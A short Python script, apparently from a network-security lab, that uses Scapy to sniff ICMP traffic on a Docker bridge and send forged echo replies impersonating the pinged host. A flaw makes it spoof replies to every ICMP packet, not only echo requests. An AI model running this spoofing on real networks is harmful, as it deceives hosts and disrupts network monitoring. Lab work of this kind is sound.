#! /usr/bin/env python3
from scapy.all import *

IFACE = "br-684777857ad7"

def spoof_reply(pkt):
	if IP in pkt and ICMP in pkt:
		ip = pkt[IP]
		icmp = pkt[ICMP]
		
		if icmp.type == 8:
			print(f"[+] Sniffed ICMP echo request: {ip.src}-> {ip.dst}")
		payload = b""
		if Raw in pkt:
			payload = pkt[Raw].load
	
		spoofed_pkt = IP(src = ip.dst, dst = ip.src) / ICMP(
			type = 0,
			id = icmp.id,
			seq = icmp.seq) / payload

		
		send(spoofed_pkt, verbose =0)

		print(f"[+] Sent spoofed ICMP echo reply: {ip.dst} -> {ip.src}")


sniff(iface = IFACE, filter = "icmp", prn = spoof_reply)


